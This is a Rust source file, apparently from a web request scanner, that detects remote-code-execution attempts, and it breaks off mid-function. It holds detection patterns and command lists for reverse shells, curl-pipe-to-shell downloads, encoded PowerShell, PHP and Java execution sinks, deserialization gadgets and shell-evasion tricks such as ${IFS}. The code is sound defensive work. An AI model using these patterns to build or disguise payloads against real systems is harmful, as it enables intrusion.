//! Remote code execution: shell command injection (metacharacter + known command + shell-looking
//! argument), command substitution, reverse shells, download-and-execute, PowerShell/cmd, PHP /
//! Python / Node / Java code primitives, and serialized-object markers.

use super::Hit;
use super::rules::Rule;
use regex::Regex;

/// Commands that are suspicious on their own after a shell metacharacter.
const STRONG: &[&str] = &[
    "id",
    "whoami",
    "uname",
    "ifconfig",
    "ipconfig",
    "systeminfo",
    "hostname",
    "netstat",
    "tasklist",
    "pwd",
    "ls",
    "dir",
    "env",
    "printenv",
    "ps",
    "lsb_release",
    "getent",
    "groups",
    "ver",
    "w",
    "last",
    "arp",
];

/// Commands that need a shell-looking argument (path, flag, number, URL, redirection).
const ARGCMD: &[&str] = &[
    "cat",
    "more",
    "less",
    "head",
    "tail",
    "nl",
    "tac",
    "wget",
    "curl",
    "nc",
    "ncat",
    "netcat",
    "ping",
    "nslookup",
    "dig",
    "rm",
    "chmod",
    "chown",
    "echo",
    "printf",
    "bash",
    "sh",
    "zsh",
    "ksh",
    "dash",
    "csh",
    "tcsh",
    "python",
    "python2",
    "python3",
    "perl",
    "ruby",
    "php",
    "node",
    "lua",
    "sleep",
    "type",
    "net",
    "powershell",
    "pwsh",
    "cmd",
    "certutil",
    "bitsadmin",
    "base64",
    "find",
    "awk",
    "telnet",
    "touch",
    "cp",
    "mv",
    "kill",
    "killall",
    "xterm",
    "socat",
    "mkfifo",
    "tftp",
    "ftp",
    "scp",
    "ssh",
    "nohup",
    "timeout",
    "sudo",
    "su",
    "crontab",
    "wmic",
    "reg",
    "rundll32",
    "regsvr32",
    "mshta",
    "cscript",
    "wscript",
    "busybox",
    "openssl",
    "xxd",
    "od",
    "strings",
    "java",
    "gcc",
    "uname",
    "id",
    "ls",
    "dir",
    "whoami",
    "nmap",
    "sort",
    "uniq",
    "grep",
    "egrep",
    "cut",
    "tr",
    "rev",
    "expr",
    "eval",
    "exec",
    "export",
    "set",
];

pub struct Rce {
    ifs: Regex,
    reverse: Regex,
    download: Regex,
    powershell: Regex,
    wincmd: Regex,
    php_exec: Regex,
    php_eval: Regex,
    php_misc: Regex,
    script: Regex,
    java: Regex,
    php_deser: Regex,
    gadget: Regex,
    shellshock: Regex,
    webshell: Regex,
    proto_pollution: Regex,
    asp_shell: Regex,
    ssi: Regex,
    ldap: Regex,
    php_split: Regex,
}

use super::gate;
use super::re;

impl Rce {
    pub fn new() -> Self {
        Rce {
            ifs: re(r"\$\{ifs\}|\$ifs\b|\$ifs\$"),
            reverse: re(concat!(
                r"/dev/(?:tcp|udp)/|\b(?:nc|ncat|netcat)(?:\.exe)?\b[^\n|;&]{0,80}\s-[a-z]*[ec]\b|\bmkfifo\s+/tmp/",
                r"|\b(?:ba)?sh\s+-i\b.{0,30}(?:>&|2>&1|\|)|\bsocat\b.{0,60}\b(?:exec|system|tcp|tcp-connect|openssl):",
                r"|\bpython[23]?\s+-c\s*['\x22].{0,120}(?:socket|pty\.spawn|subprocess|os\.dup2)",
                r"|\bperl\s+-e\s*['\x22].{0,80}socket|\bphp\s+-r\s*['\x22].{0,80}fsockopen|\bruby\s+-rsocket",
                r"|\btelnet\s+\S+\s+\d+\s*\|\s*/bin/(?:ba)?sh"
            )),
            download: re(concat!(
                r"\b(?:curl|wget|fetch)\b[^\n]{0,200}?\|\s*(?:sudo\s+)?(?:/bin/|/usr/bin/)?(?:ba|z|k|da)?sh\b",
                r"|\b(?:curl|wget)\b[^\n]{0,200}?\|\s*(?:python[23]?|perl|php|ruby|node)\b",
                r"|\b(?:wget|curl)\b[^\n]{0,200}?(?:\s-o\s*|\s-O\s*|>\s*)/(?:tmp|dev/shm|var/tmp)/",
                r"|\bchmod\s+(?:\+x|[0-7]{3,4})\s+/(?:tmp|dev/shm|var/tmp)/",
                r"|\b(?:wget|curl)\s+(?:-[a-z]+\s+)*(?:https?|ftp)://\S+\s*(?:;|&&)\s*(?:sh|bash|chmod|\./)"
            )),
            powershell: re(concat!(
                r"\b(?:powershell|pwsh)(?:\.exe)?\b[^\n]{0,120}?\s[-/](?:e|en|enc|enco|encod|encodedcommand|ec|nop|noprofile|noni|noninteractive|w\s+h|w\s+hidden|windowstyle\s+hidden|ep\s+bypass|exec\s+bypass|executionpolicy\s+bypass|c|command)\b",
                r"|\biex\s*\(|\binvoke-expression\b|\.downloadstring\s*\(|\.downloadfile\s*\(|new-object\s+(?:system\.)?net\.webclient",
                r"|\[system\.convert\]::frombase64string|invoke-webrequest[^\n|]{0,200}\|\s*iex\b|\biwr\b[^\n|]{0,200}\|\s*iex\b"
            )),
            wincmd: re(concat!(
                r"\bcmd(?:\.exe)?\s*/[ck]\s|\bcertutil(?:\.exe)?\s+-urlcache|\bbitsadmin(?:\.exe)?\s+/transfer",
                r"|\bmshta(?:\.exe)?\s+(?:https?|javascript|vbscript):|\bregsvr32(?:\.exe)?\s+/s\s+/n\s+/u\s+/i:",
                r"|\brundll32(?:\.exe)?\s+javascript:"
            )),
            php_exec: re(
                r#"(?:^|[^.\w$>])(?:system|exec|shell_exec|passthru|popen|proc_open|pcntl_exec)\s*\(\s*(?:['"`$]|chr\s*\(|base64_decode|str_rot13)"#,
            ),
            php_eval: re(
                r#"(?:^|[^.\w$>])(?:eval|assert)\s*\(\s*(?:\$_|\$\w+\s*\)|base64_decode|gzinflate|gzuncompress|str_rot13|stripslashes|hex2bin|['"]\s*(?:system|exec|passthru|shell_exec|phpinfo|echo|print|die|file_put_contents|\$_|`))"#,
            ),
            php_misc: re(concat!(
                r"<\?php|<\?=|\bphpinfo\s*\(\s*\)|\bcreate_function\s*\(",
                r#"|\b(?:include|require)(?:_once)?\s*\(?\s*['"]?(?:https?|ftp|php|data|expect|zip|phar)://"#,
                r#"|\bcall_user_func(?:_array)?\s*\(\s*['"]?(?:system|exec|passthru|assert|shell_exec)"#,
                r"|\$_(?:get|post|request|cookie)\s*\[[^\]]{0,40}\]\s*\)\s*;"
            )),
            script: re(concat!(
                r"__import__\s*\(|\bos\.(?:system|popen|exec[lv]p?e?|spawn[lv]p?e?)\s*\(",
                r"|\bsubprocess\.(?:call|run|popen|check_output|check_call|getoutput|getstatusoutput)\s*\(",
                r"|\bimportlib\.import_module\s*\(|\beval\s*\(\s*compile\s*\(|\bexec\s*\(\s*['\x22]import\s",
                r#"|require\s*\(\s*['"`]child_process['"`]\s*\)|\bchild_process\b|process\.mainmodule|process\.binding\s*\("#,
                r#"|\.constructor\s*\(\s*['"]return\s+process|\b(?:exec|spawn)sync\s*\(|\bkernel\.(?:exec|system|spawn)\b|\bio\.popen\s*\("#,
            )),
            java: re(concat!(
                r"java\.lang\.(?:runtime|processbuilder)\b|getruntime\s*\(\s*\)\s*\.\s*exec|\bnew\s+processbuilder\s*\(",
                r"|#_memberaccess|@ognl\.ognlcontext|ognlcontext|#context\s*(?:\[|\.\s*get\s*\()|%\{\s*\(?\s*#|\(#[a-z_]+\s*=|@java\.lang\.",
                r"|(?:^|[^\w])#[a-z_]+\s*=\s*#(?:context|_memberaccess|application|request|session|parameters|attr)\b",
                r"|\bt\s*\(\s*java\.|class\.module\.classloader|\bclass\.classloader|\.getclass\s*\(\s*\)\s*\.\s*forname\s*\(",
                r"|javax\.script\.scriptenginemanager|\bscriptenginemanager\s*\("
            )),
            php_deser: re(r#"(?:^|[;{\s"'|])[oc]:\d+:"[a-z_\\][a-z0-9_\\]*":\d+:\{"#),
            gadget: re(concat!(
                r#"["']?[$@_]{1,2}type["']?\s*:\s*["'](?:system\.|microsoft\.|com\.sun\.|org\.apache\.|java\.|javax\.|com\.mchange|org\.springframework)"#,
                r"|!!python/(?:object|name|module|apply)|!!(?:javax|java|com\.sun|org\.apache)\.|!ruby/(?:object|hash)|tag:yaml\.org,2002:python/",
                r"|\bc(?:os|posix|subprocess|__builtin__|builtins)\n(?:system|popen|eval|exec|call|check_output)\n",
                r"|system\.windows\.data\.objectdataprovider|system\.diagnostics\.process,|typeconfusedelegate"
            )),
            shellshock: re(r"\(\s*\)\s*\{\s*(?::\s*;|[a-z_]+\s*;)?\s*\}\s*;"),
            webshell: re(concat!(
                r"<\?php|<%@\s*page[^%]{0,200}%>[\s\S]{0,4000}(?:runtime|processbuilder|exec)",
                r#"|<%[\s\S]{0,400}request\.getparameter[\s\S]{0,400}(?:exec|runtime)|<script\s+runat\s*=\s*["']?server|eval\s*\(\s*request\s*[\(\.\[]"#
            )),
            proto_pollution: re(
                r#"__proto__\s*(?:\[|\.\s*[a-z_$]|["']?\s*[:\]])|^\s*__proto__\s*$|\bconstructor\s*(?:\[\s*["']?|\.\s*)prototype\b"#,
            ),
            asp_shell: re(concat!(
                r"server\.scripttimeout\s*=.{0,80}on\s+error\s+resume\s+next|\bexecute(?:global)?\s*\(\s*request\b",
                r#"|\beval\s*\(\s*request\b|createobject\s*\(\s*["']wscript\.shell"#
            )),
            ssi: re(
                r"<!--\s*#\s*(?:exec|include|echo|config|set|printenv|fsize|flastmod|if|elif)\b",
            ),
            // PHP sink called through a comment split (`file_put_contents/**/(`), or inside a
            // CMS template condition (`{pboot:if(...)}`, `{dede:field ... runphp='yes'}`).
            php_split: re(concat!(
                r"\b(?:file_put_contents|file_get_contents|fwrite|fputs|fopen|readfile|system|exec|passthru|shell_exec|popen|proc_open|assert|eval|call_user_func(?:_array)?|create_function|base64_decode|phpinfo|implode|chr)\s*(?:/\*[^*]{0,40}\*/\s*)+\(",
                r"|\{[a-z0-9_]{1,24}(?:/[a-z0-9_]{1,24}){0,3}:if\s*\([^}]{0,300}\b(?:file_put_contents|file_get_contents|fwrite|fopen|system|exec|passthru|shell_exec|assert|eval|call_user_func|base64_decode|implode|phpinfo|chr)\s*(?:/\*[^*]{0,40}\*/\s*)*\(",
                r#"|\{[a-z]{2,12}:[a-z]{1,24}\b[^}]{0,200}\brunphp\s*=\s*['"]?yes"#,
                r"|\bruntime\.getruntime\s*\(\s*\)[^\n]{0,80}\.exec\s*\(",
                // String built from character codes: `chr(121)+chr(101)+chr(115)`, `chr(97).chr(98)`.
                r"|\bchr\s*\(\s*\d{1,3}\s*\)\s*[+.]\s*chr\s*\(\s*\d{1,3}\s*\)\s*[+.]\s*chr\s*\(\s*\d{1,3}\s*\)"
            )),
            ldap: re(concat!(
                r"\(\s*[&|!]\s*\(\s*[a-z][\w.;-]*\s*[~<>]?=|\*\s*\)\s*\(\s*[|&!]?\s*\(?\s*[a-z][\w.;-]*\s*[~<>]?=",
                r"|\)\s*\(\s*[|&!]\s*\(|\*\s*\)\s*\(\s*\(\s*[|&!]|\)\s*\(\s*[&|]\s*\)|\b[a-z][\w-]*(?::dn)?:[0-9]+(?:\.[0-9]+){2,}:=|\bobjectclass\s*=\s*\*"
            )),
        }
    }

    /// `text` keeps original case (needed for base64 markers); `lower` is its ASCII-lowercased twin.
    /// `gates`: the engine's `gate::*` bits for `lower`.
    pub fn scan(
        &self,
        text: &str,
        lower: &str,
        name: &str,
        shell: bool,
        gates: u64,
        out: &mut Vec<Hit>,
    ) {
        let b = lower.as_bytes();
        let push = |out: &mut Vec<Hit>, rule: Rule, m: regex::Match| {
            out.push(Hit {
                rule,
                start: m.start(),
                end: m.end(),
            })
        };

        if shell {
            shell_commands(lower, out);
            if gates & gate::RCE_SUBST != 0 || memchr::memchr(b'`', b).is_some() {
                substitution(lower, out);
            }
            if gates & gate::RCE_IFS != 0
                && let Some(m) = self.ifs.find(lower)
            {
                push(out, Rule::RceIfs, m);
            }
            // Every alternative needs whitespace (`\s`, Unicode: any non-ASCII text may have it),
            // `/dev/` or `socat ...:`.
            if (!b.is_ascii()
                || has_space(b)
                || memchr::memchr(b':', b).is_some()
                || gates & gate::RCE_DEV != 0)
                && let Some(m) = self.reverse.find(lower)
            {
                push(out, Rule::RceReverseShell, m);
            }
            if gates & gate::RCE_DOWNLOAD != 0
                && let Some(m) = self.download.find(lower)
            {
                push(out, Rule::RceDownloadExec, m);
            }
            if let Some(m) = self.wincmd.find(lower) {
                push(out, Rule::RceWindowsCmd, m);
            }
        }
        if gates & gate::RCE_SHELLSHOCK != 0
            && let Some(m) = self.shellshock.find(lower)
        {
            push(out, Rule::RceShellshock, m);
        }
        if let Some(m) = self.powershell.find(lower) {
            push(out, Rule::RcePowershell, m);
        }
        // Literal gates below are necessary conditions of each regex (every match contains one
        // of the literals), so a regex only scans values that can match it.
        let paren = memchr::memchr(b'(', b).is_some();
        if (paren || gates & gate::RCE_PHP_OPEN != 0)
            && let Some(m) = (gates & gate::RCE_PHP_EXEC != 0)
                .then(|| self.php_exec.find(lower))
                .flatten()
                .or_else(|| {
                    (gates & gate::RCE_PHP_EVAL != 0)
                        .then(|| self.php_eval.find(lower))
                        .flatten()
                })
                .or_else(|| {
                    (gates & gate::RCE_PHP_MISC != 0)
                        .then(|| self.php_misc.find(lower))
                        .flatten()
                })
        {
            push(out, Rule::RcePhpCode, m);
        }
        // Every alternative needs `(` except the `runphp='yes'` template one.
        if (paren || gates & gate::RCE_RUNPHP != 0)
            && let Some(m) = self.php_split.find(lower)
        {
            push(out, Rule::RcePhpCode, m);
        }
        // ThinkPHP dispatcher abuse (`s=index/\think\app/invokefunction`).
        if gates & gate::RCE_THINKPHP != 0 && lower.contains("think") {
            out.push(Hit {
                rule: Rule::RcePhpCode,
                start: 0,
                end: lower.len().min(64),
            });
        }
        if let Some(m) = self.script.find(lower) {
            push(out, Rule::RceScriptCode, m);
        }
        if gates & gate::RCE_JAVA != 0
            && let Some(m) = self.java.find(lower)
        {
            push(out, Rule::RceJavaExpr, m);
        }
        if gates & gate::RCE_PROTO != 0
            && let Some(m) = self.proto_pollution.find(lower)
        {
            push(out, Rule::RceProtoPollution, m);
        }
        if let Some(m) = self.asp_shell.find(lower) {
            push(out, Rule::RceAspShell, m);
        }
        if gates & gate::RCE_SSI != 0
            && let Some(m) = self.ssi.find(lower)
        {
            push(out, Rule::SsiDirective, m);
        }
        if ldap_gate(b)
            && let Some(m) = self.ldap.find(lower)
        {
            push(out, Rule::LdapInjection, m);
        }
        if gates & gate::RCE_DESER != 0 {
            deser_markers(text, lower, out);
        }
        if php_deser_gate(b)
            && let Some(m) = self.php_deser.find(lower)
        {
            push(out, Rule::RcePhpDeser, m);
        }
        if gates & gate::RCE_GADGET != 0
            && let Some(m) = self.gadget.find(lower)
        {
            push(out, Rule::RceGadgetDeser, m);
        }
        if matches!(name, "$type" | "@type" | "__type") {
            let l = lower.trim_start();
            if [
                "system.",
                "microsoft.",
                "com.sun.",
                "org.apache.",
                "java.",
                "javax.",
                "org.springframework",
                "com.mchange",
            ]
            .iter()
            .any(|p| l.starts_with(p))
            {
                out.push(Hit {
                    rule: Rule::RceGadgetDeser,
                    start: 0,
                    end: lower.len().min(80),
                });
            }
        }
    }

    /// Restricted checks for uploaded file content / binary bodies.
    pub fn scan_file(&self, text: &str, lower: &str, out: &mut Vec<Hit>) {
        if let Some(m) = self.webshell.find(lower) {
            out.push(Hit {
                rule: Rule::RceWebshellUpload,
                start: m.start(),
                end: m.end(),
            });
        } else if let Some(at) = php_short_echo(lower) {
            out.push(Hit {
                rule: Rule::RceWebshellUpload,
                start: at,
                end: (at + 80).min(lower.len()),
            });
        }
        deser_markers(text, lower, out);
    }
}

/// `<?=` that opens PHP code: a variable (`<?=$_GET[0]`) or a call (`<?= system(...)`,
/// `` <?=`id` ``) closed by `;` or `?>`. The three bytes alone turn up by chance in every few
/// megabytes of JPEG, PDF or ZIP data, so on their own they are not evidence; a polyglot image
/// carrying real PHP still matches.
fn php_short_echo(lower: &str) -> Option<usize> {
    let b = lower.as_bytes();
    let mut from = 0;
    while let Some(p) = memchr::memmem::find(&b[from..], b"<?=") {
        let at = from + p;
        from = at + 3;
        let mut k = at + 3;
        while k < b.len() && matches!(b[k], b' ' | b'\t' | b'\n' | b'\r') {
            k += 1;
        }
        let code = match b.get(k) {
            Some(b'$') => b
                .get(k + 1)
                .is_some_and(|c| c.is_ascii_lowercase() || *c == b'_'),
            Some(b'`') => true,
            Some(c) if c.is_ascii_lowercase() || *c == b'_' => {
                let mut e = k;
                while e < b.len() && (b[e].is_ascii_alphanumeric() || b[e] == b'_') {
                    e += 1;
                }
                while e < b.len() && b[e] == b' ' {
                    e += 1;
                }
                e - k >= 2 && b.get(e) == Some(&b'(')
            }
            _ => false,
        };
        if !code {
            continue;
        }
        let tail = &b[k..b.len().min(k + 400)];
        if tail.contains(&b';') || memchr::memmem::find(tail, b"?>").is_some() {
            return Some(at);
        }
    }
    None
}

/// PHP functions an attacker passes as a callback name.
const PHP_CALLABLES: &[&str] = &[
    "call_user_func",
    "call_user_func_array",
    "system",
    "exec",
    "shell_exec",
    "passthru",
    "popen",
    "proc_open",
    "pcntl_exec",
    "assert",
    "create_function",
    "file_put_contents",
    "phpinfo",
    "invokefunction",
];

/// A request parameter that names a dangerous PHP callable (`function=call_user_func`,
/// `callback=system`): the ThinkPHP / callback-injection pattern.
pub fn php_callable_param(name: &str, lower: &str) -> bool {
    matches!(
        name.to_ascii_lowercase().as_str(),
        "function" | "func" | "callback" | "cb" | "call" | "filter" | "handler"
    ) && PHP_CALLABLES.contains(&lower.trim())
}

/// Literal gates of the PHP / Java / gadget regexes (every match contains one of the strings)
/// and the plain substring tests of `Rce::scan`, found by the engine's prefilter pass
/// (`super::gate`). A gate bit is set exactly when one of its strings occurs in the value.
pub(crate) const GATES: &[(u64, &[&str])] = &[
    (gate::RCE_SUBST, &["$("]),
    (gate::RCE_IFS, &["$ifs", "${ifs}"]),
    (gate::RCE_DOWNLOAD, &["curl", "wget", "fetch", "chmod"]),
    (gate::RCE_SHELLSHOCK, &["() {", "(){", "( ) {"]),
    (gate::RCE_PHP_OPEN, &["<?", "$_"]),
    (gate::RCE_RUNPHP, &["runphp"]),
    (gate::RCE_THINKPHP, &["invokefunction"]),
    (gate::RCE_PROTO, &["__proto__", "prototype"]),
    (gate::RCE_SSI, &["<!--"]),
    // `deser_markers`, lowercased (the value is the ASCII-lowercase twin of the text searched).
    (gate::RCE_DESER, &["ro0ab", "aaeaaad/////", "aced0005"]),
    (gate::RCE_DEV, &["/dev/"]),
    (
        gate::RCE_PHP_EXEC,
        &["system", "exec", "passthru", "popen", "proc_open"],
    ),
    (gate::RCE_PHP_EVAL, &["eval", "assert"]),
    (
        gate::RCE_PHP_MISC,
        &[
            "<?",
            "phpinfo",
            "create_function",
            "include",
            "require",
            "call_user_func",
            "$_",
        ],
    ),
    (
        gate::RCE_JAVA,
        &[
            "java.",
            "getruntime",
            "processbuilder",
            "#_memberaccess",
            "ognlcontext",
            "#context",
            "%{",
            "(#",
            "classloader",
            "getclass",
            "scriptenginemanager",
        ],
    ),
    (
        gate::RCE_GADGET,
        &[
            "$type",
            "@type",
            "_type",
            "!!",
            "!ruby/",
            "tag:yaml.org",
            "cos\n",
            "cposix\n",
            "csubprocess\n",
            "c__builtin__\n",
            "cbuiltins\n",
            "objectdataprovider",
            "system.diagnostics.process,",
            "typeconfusedelegate",
        ],
    ),
];

fn next_non_space(b: &[u8], i: usize) -> Option<u8> {
    b[i..].iter().copied().find(|c| !c.is_ascii_whitespace())
}

/// Necessary condition of the LDAP regex: `( &|!`, `) (`, `* )`, `:=` or `objectclass`.
fn ldap_gate(b: &[u8]) -> bool {
    memchr::memchr3_iter(b'(', b')', b'*', b).any(|i| {
        let n = next_non_space(b, i + 1);
        match b[i] {
            b'(' => matches!(n, Some(b'&' | b'|' | b'!')),
            b')' => n == Some(b'('),
            _ => n == Some(b')'),
        }
    }) || memchr::memmem::find(b, b":=").is_some()
        || memchr::memmem::find(b, b"objectclass").is_some()
}

/// Necessary condition of the PHP-serialization regex: `o:` / `c:` followed by a digit.
fn php_deser_gate(b: &[u8]) -> bool {
    memchr::memchr_iter(b':', b).any(|i| {
        i > 0 && matches!(b[i - 1], b'o' | b'c') && b.get(i + 1).is_some_and(u8::is_ascii_digit)
    })
}

fn deser_markers(text: &str, lower: &str, out: &mut Vec<Hit>) {
    let tb = text.as_bytes();
    for marker in [&b"rO0AB"[..], &b"AAEAAAD/////"[..]] {
        let mut from = 0;
        while let Some(p) = memchr::memmem::find(&tb[from..], marker) {
            let at = from + p;
            let prev_ok = at == 0
                || !(tb[at - 1].is_ascii_alphanumeric()
                    || tb[at - 1] == b'+'
                    || tb[at - 1] == b'/');
            if prev_ok {
                out.push(Hit {
                    rule: Rule::RceJavaDeser,
                    start: at,
                    end: at + marker.len() + 16,
                });
                return;
            }
            from = at + 1;
        }
    }
    let lb = lower.as_bytes();
    let mut from = 0;
    while let Some(p) = memchr::memmem::find(&lb[from..], b"aced0005") {
        let at = from + p;
        if at == 0 || !lb[at - 1].is_ascii_hexdigit() {
            out.push(Hit {
                rule: Rule::RceJavaDeser,
                start: at,
                end: at + 24,
            });
            return;
        }
        from = at + 1;
    }
}

/// Any ASCII whitespace byte (what `\s` matches in ASCII text).
fn has_space(b: &[u8]) -> bool {
    memchr::memchr3(b' ', b'\t', b'\n', b).is_some()
        || memchr::memchr3(b'\r', 0x0b, 0x0c, b).is_some()
}

fn is_ws(c: u8) -> bool {
    matches!(c, b' ' | b'\t' | b'\n' | b'\r' | 0x0b | 0x0c)
}

/// Skip whitespace and shell whitespace substitutes (`${IFS}`, `$IFS$9`, `{`, `<`).
fn skip_space(b: &[u8], mut i: usize) -> (usize, bool) {
    let start = i;
    loop {
        if i < b.len() && is_ws(b[i]) {
            i += 1;
        } else if b[i..].starts_with(b"${ifs}") {
            i += 6;
        } else if b[i..].starts_with(b"$ifs") {
            i += 4;
            if b[i..].starts_with(b"$9") {
                i += 2;
            }
        } else {
            break;
        }
    }
    (i, i > start)
}

/// Shell glob `pat` (`?`, `*`, `[...]` as any one character) against `name`.
fn shell_glob(pat: &[u8], name: &[u8]) -> bool {
    match pat.split_first() {
        None => name.is_empty(),
        Some((b'*', rest)) => (0..=name.len()).any(|i| shell_glob(rest, &name[i..])),
        Some((b'?', rest)) => !name.is_empty() && shell_glob(rest, &name[1..]),
        Some((b'[', rest)) => match rest.iter().position(|c| *c == b']') {
            Some(close) if !name.is_empty() => {
                let set = &rest[..close];
                let neg = set.first().is_some_and(|c| matches!(c, b'!' | b'^'));
                let hit = set.contains(&name[0]);
                (hit != neg) && shell_glob(&rest[close + 1..], &name[1..])
            }
            _ => false,
        },
        Some((c, rest)) => name.first() == Some(c) && shell_glob(rest, &name[1..]),
    }
}

/// A command name spelled with shell wildcards (`c?t`, `/b?n/w*ami`): the known command it
/// expands to, if one does. At least one literal letter is needed (`???` names nothing).
fn glob_command(name: &str) -> Option<&'static str> {
    if name.len() > 16
        || !name.bytes().any(|c| matches!(c, b'?' | b'*' | b'['))
        || !name.bytes().any(|c| c.is_ascii_alphabetic())
    {
        return None;
    }
    STRONG
        .iter()
        .chain(ARGCMD.iter())
        .find(|c| c.len() > 1 && shell_glob(name.as_bytes(), c.as_bytes()))
        .copied()
}

/// Read a command word starting at `i`; returns (basename without quotes/escapes, end).
fn read_command(b: &[u8], i: usize) -> (String, usize) {
    let mut j = i;
    while j < b.len()
        && (b[j].is_ascii_alphanumeric()
            || matches!(
                b[j],
                b'_' | b'.'
                    | b'/'
                    | b'\\'
                    | b'\''
                    | b'"'
                    | b'-'
                    | b':'
                    | b'?'
                    | b'*'
                    | b'['
                    | b']'
                    | b'$'
                    | b'@'
                    | b'{'
                    | b'}'
            ))
    {
        // Stop at a quote that is followed by whitespace (end of a quoted token).
        j += 1;
        if j - i > 64 {
            break;
        }
    }
    let raw = &b[i..j];
    // Basename split on '/', and on '\' when it looks like a Windows path.
    let s = String::from_utf8_lossy(raw);
    let mut name: String = s.rsplit('/').next().unwrap_or("").to_string();
    if name.contains(":\\") || name.matches('\\').count() > 1 {
        name = name.rsplit('\\').next().unwrap_or("").to_string();
    }
    let name: String = name
        .chars()
        .filter(|c| !matches!(c, '\'' | '"' | '\\'))
        .collect();
    // Empty expansions inside a word (`u$@name`, `who$1ami`, `ca$*t`) vanish in the shell.
    let name = strip_empty_expansions(&name);
    let name = name.strip_suffix(".exe").unwrap_or(&name).to_string();
    if let Some(cmd) = glob_command(&name) {
        return (cmd.to_string(), j);
    }
    (name, j)
}

/// Remove `$@`, `$*`, `$0`-`$9` and `${}` from a word: they expand to nothing in a fresh shell.
fn strip_empty_expansions(s: &str) -> String {
    if !s.contains('$') {
        return s.to_string();
    }
    let b = s.as_bytes();
    let mut out = String::with_capacity(s.len());
    let mut i = 0;
    while i < b.len() {
        if b[i] == b'$'
            && i + 1 < b.len()
            && (matches!(b[i + 1], b'@' | b'*') || b[i + 1].is_ascii_digit())
        {
            i += 2;
            continue;
        }
        if b[i] == b'$' && b.get(i + 1) == Some(&b'{') && b.get(i + 2) == Some(&b'}') {
            i += 3;
            continue;
        }
        out.push(b[i] as char);
        i += 1;
    }
    out
}

/// `x.attacker.example`, `10.0.0.1`: hostname-shaped argument for network commands.
fn arg_is_host(b: &[u8], i: usize) -> bool {
    let mut j = i;
    let mut dots = 0;
    while j < b.len() && (b[j].is_ascii_alphanumeric() || b[j] == b'-' || b[j] == b'.') {
        if b[j] == b'.' {
            if j == i || j + 1 >= b.len() || !b[j + 1].is_ascii_alphanumeric() {
                return false;
            }
            dots += 1;
        }
        j += 1;
    }
    dots >= 1 && j > i
}

fn arg_looks_shell(b: &[u8], i: usize) -> bool {
    if i >= b.len() {
        return false;
    }
    let c = b[i];
    if matches!(
        c,
        b'/' | b'-'
            | b'.'
            | b'~'
            | b'$'
            | b'\\'
            | b'\''
            | b'"'
            | b'>'
            | b'<'
            | b'%'
            | b'{'
            | b'`'
            | b'*'
    ) || c.is_ascii_digit()
    {
        return true;
    }
    let rest = &b[i..];
    rest.starts_with(b"http")
        || rest.starts_with(b"ftp:")
        || (rest.len() > 2
            && rest[1] == b':'
            && rest[0].is_ascii_alphabetic()
            && matches!(rest[2], b'\\' | b'/'))
}

/// The whole value is a shell command line (`id`, `ls -la /`, `cat /etc/passwd`): used for the
/// `shell.php?cmd=...` web-shell access check, where no metacharacter precedes the command.
pub fn looks_like_command(lower: &str) -> bool {
    let t = lower.trim();
    if t.len() < 2 {
        return false;
    }
    let mut out = Vec::new();
    shell_commands(&format!(";{t}"), &mut out);
    !out.is_empty()
}

fn shell_commands(lower: &str, out: &mut Vec<Hit>) {
    let b = lower.as_bytes();
    // A line break separates commands only when it is injected at the very start of the value
    // (`%0aid`); inside multi-line text ("Requirements:\nPython 3.12") it is just prose. So past
    // the leading whitespace only `;`, `|` and `&` start a command: jump between those.
    let lead = b.iter().take_while(|x| x.is_ascii_whitespace()).count();
    let mut i = 0;
    while i < b.len() {
        let c = b[i];
        // A line break also starts a command when the next line begins with an absolute path
        // (`127.0.0.1%0a/bin/cat …`): prose lines do not start with `/`.
        let is_meta = matches!(c, b';' | b'|' | b'&')
            || matches!(c, b'\n' | b'\r') && (i < lead || b.get(i + 1).is_some_and(|n| *n == b'/'));
        if !is_meta {
            if i < lead {
                i += 1;
            } else {
                let next_nl =
                    memchr::memchr(b'\n', &b[i..]).filter(|p| b.get(i + p + 1) == Some(&b'/'));
                match (memchr::memchr3(b';', b'|', b'&', &b[i..]), next_nl) {
                    (Some(p), Some(q)) => i += p.min(q),
                    (Some(p), None) | (None, Some(p)) => i += p,
                    (None, None) => break,
                }
            }
            continue;
        }
        let meta_at = i;
        let mut k = i + 1;
        while k < b.len() && matches!(b[k], b'|' | b'&' | b';') {
            k += 1;
        }
        i = k;
        let (mut k, _) = skip_space(b, k);
        // Grouping / substitution openers.
        while k < b.len() && matches!(b[k], b'{' | b'(' | b'`' | b'!') {
            k += 1;
        }
        let (k2, _) = skip_space(b, k);
        k = k2;
        if k >= b.len()
            || !(b[k].is_ascii_alphabetic() || b[k] == b'/' || b[k] == b'\\' || b[k] == b'.')
        {
            continue;
        }
        let (name, end) = read_command(b, k);
        if name.is_empty() {
            continue;
        }
        let strong = STRONG.contains(&name.as_str());
        let argcmd = ARGCMD.contains(&name.as_str());
        if !strong && !argcmd {
            continue;
        }
        let (after, spaced) = skip_space(b, end);
        let brace_arg = end < b.len() && b[end] == b',';
        let hit = if strong && name.len() == 1 {
            // `w` (who is logged in) is a single letter: random tokens contain ";w&" and ";w/".
            after >= b.len() || matches!(b[after], b';' | b'|' | b'\n' | b'#')
        } else if strong {
            after >= b.len()
                || matches!(
                    b[after],
                    b'-' | b'/'
                        | b';'
                        | b'|'
                        | b'&'
                        | b'#'
                        | b'>'
                        | b'<'
                        | b'`'
                        | b')'
                        | b'\''
                        | b'"'
                        | b'$'
                        | b'}'
                        | b'\n'
                )
        } else {
            let arg_at = if brace_arg { end + 1 } else { after };
            let net = matches!(
                name.as_str(),
                "nslookup"
                    | "dig"
                    | "ping"
                    | "curl"
                    | "wget"
                    | "nc"
                    | "ncat"
                    | "telnet"
                    | "ssh"
                    | "host"
            );
            if name == "set" {
                // Windows `set /a 3482*7301` arithmetic probe; "set 2 plates" is prose.
                spaced && (b[arg_at..].starts_with(b"/a ") || b[arg_at..].starts_with(b"/p "))
            } else {
                (spaced || brace_arg)
                    && (arg_looks_shell(b, arg_at) || net && arg_is_host(b, arg_at))
                    || end < b.len() && b[end] == b'<'
            }
        };
        if hit {
            out.push(Hit {
                rule: Rule::RceShellCommand,
                start: meta_at,
                end: (after + 24).min(b.len()),
            });
            return;
        }
    }
}

fn substitution(lower: &str, out: &mut Vec<Hit>) {
    let b = lower.as_bytes();
    // $( cmd ... )
    let mut from = 0;
    while let Some(p) = memchr::memmem::find(&b[from..], b"$(") {
        let at = from + p;
        from = at + 2;
        let (k, _) = skip_space(b, at + 2);
        let (name, end) = read_command(b, k);
        if STRONG.contains(&name.as_str()) || ARGCMD.contains(&name.as_str()) {
            let close = b[end..].iter().position(|&c| c == b')').map(|p| end + p);
